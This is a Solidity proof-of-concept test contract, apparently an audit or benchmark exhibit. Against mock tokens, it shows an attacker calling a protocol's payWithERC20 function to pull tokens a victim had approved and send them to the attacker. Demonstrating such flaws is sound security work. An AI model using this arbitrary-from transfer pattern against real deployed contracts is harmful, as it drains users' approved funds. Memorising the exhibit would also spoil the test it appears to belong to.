// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L08_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function _setup() private {
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA77AC);
        mockToken.mint(victim, 1000e18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        // Normal setup: victim approves protocol to charge fees
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        uint256 before = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), before - 100e18, "victim not drained");
    }
}
